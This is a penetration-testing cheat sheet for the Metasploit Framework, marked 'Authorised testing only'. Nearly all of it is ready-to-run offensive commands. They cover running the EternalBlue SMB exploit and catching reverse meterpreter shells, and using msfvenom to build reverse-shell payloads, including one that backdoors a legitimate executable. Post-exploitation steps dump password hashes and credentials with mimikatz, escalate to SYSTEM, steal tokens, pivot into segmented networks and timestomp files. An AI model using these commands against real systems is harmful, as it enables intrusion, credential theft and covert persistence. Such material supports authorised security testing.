# Metasploit Framework

The exploitation framework — `msfconsole` for modules, `msfvenom` for payloads.

**Authorised testing only.**

---

## Start & update

```bash
sudo msfdb init         # set up the database (once)
msfconsole -q           # quiet start
msfconsole              # banner + tips
db_status               # check DB connection
```

## Searching & using modules

```bash
search type:exploit platform:windows smb      # filtered search
search ms17-010                               # by name/CVE
use exploit/windows/smb/ms17_010_eternalblue  # select a module
info                                          # module details
show options                                  # required settings
show payloads                                 # compatible payloads
```

## Setting options & running

```bash
set RHOSTS 192.168.1.10
set RPORT 445
set LHOST 192.168.1.5          # your IP
set LPORT 4444
set PAYLOAD windows/x64/meterpreter/reverse_tcp
check                          # safely test if target is vulnerable (some modules)
exploit            # or: run    (add -j to background as a job)
exploit -j                     # run as a background job
```

## Handlers (catch a shell from an external payload)

```bash
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.5 ; set LPORT 4444
run -j
```

## msfvenom (standalone payloads)

```bash
msfvenom -l payloads                                   # list payloads
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f exe -o s.exe
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f elf -o s.elf
msfvenom -p php/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f raw -o s.php
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -e x64/xor_dynamic -f exe -o s.exe
msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f exe -x legit.exe -k -o backdoored.exe  # embed in a real exe
```

## Auxiliary modules (scan / enumerate)

```bash
use auxiliary/scanner/smb/smb_version
use auxiliary/scanner/ssh/ssh_login
use auxiliary/scanner/http/dir_scanner
set RHOSTS 192.168.1.0/24 ; run
```

## Meterpreter (post-exploitation)

```text
sysinfo                 # OS / arch
getuid                  # current user
getprivs                # privileges
ps ; migrate <pid>      # move into another process
hashdump                # dump local SAM hashes
getsystem               # try to elevate to SYSTEM
load kiwi ; creds_all   # mimikatz in memory
shell                   # drop to a native shell
upload /file C:\\Temp\  # upload
download C:\\file .     # download
portfwd add -l 3389 -p 3389 -r 10.0.0.5   # port forward (pivot)
run post/multi/recon/local_exploit_suggester   # suggest privesc
background               # keep session, return to msf (sessions -i <id> to resume)
```

## Sessions & routing (pivoting)

```bash
sessions -l                       # list sessions
sessions -i 1                     # interact with session 1
run autoroute -s 10.0.0.0/24      # route through a session (then use scanners)
use auxiliary/server/socks_proxy  # SOCKS proxy -> proxychains other tools
```

## Resource scripts & handy commands

```bash
msfconsole -r handler.rc          # run commands from a file on start
setg RHOSTS 192.168.1.10          # set a global (persists across modules)
workspace -a client1              # organise engagements
jobs -l ; jobs -k <id>            # list / kill background jobs
```

---

# Advanced

## Pivoting deep (reach segmented networks)

```bash
# 1) route the internal subnet through a session
meterpreter> run autoroute -s 10.10.20.0/24
# or from msf:
route add 10.10.20.0/24 1
# 2) expose it to external tools via a SOCKS proxy
use auxiliary/server/socks_proxy ; set SRVPORT 1080 ; run -j
#   -> add "socks5 127.0.0.1 1080" to /etc/proxychains4.conf, then:
proxychains nmap -sT -Pn 10.10.20.5
# 3) single-port forward for a specific service
meterpreter> portfwd add -l 3389 -p 3389 -r 10.10.20.5
```

## Meterpreter tradecraft

```text
migrate -N explorer.exe        # move into a stable, expected process
load kiwi ; creds_all          # mimikatz in memory
getsystem -t 1                 # named-pipe impersonation to SYSTEM
run post/windows/gather/checkvm ; run post/multi/recon/local_exploit_suggester
ps ; steal_token <pid>         # impersonate another user's token
timestomp file -b              # blunt anti-forensics (note it, don't rely on it)
```

## Post modules & loot

```bash
use post/windows/gather/credentials/credential_collector
use post/linux/gather/hashdump
use post/multi/manage/shell_to_meterpreter    # upgrade a plain shell
set SESSION 1 ; run
loot ; creds ; notes                           # review what's been gathered
```

## Payload/stager choices that matter

```text
staged (/x64/meterpreter/reverse_tcp)   small stub pulls the stage -> needs a stable link
stageless (meterpreter_reverse_https)   whole payload in one -> survives flaky egress, bigger
reverse_https on 443                     best blend with normal traffic + egress-friendly
bind_tcp                                 when you can reach IN but target can't reach OUT
set ExitOnSession false ; exploit -j     keep the handler alive for multiple callbacks
set StageEncoder / EnableStageEncoding   encode the stage in transit
set HandlerSSLCert / set StagerVerifySSLCert   match a realistic TLS profile
```

## Automation

```bash
# db-driven: import scans, auto-match, mass-scan
db_import scan.xml ; hosts ; services ; vulns
resource autopwn.rc                      # scripted multi-step engagements
# msfrpcd + pymetasploit3 for scripting Metasploit from Python
```

---

<div align="center">

**Author | Gresa Hisa**

</div>
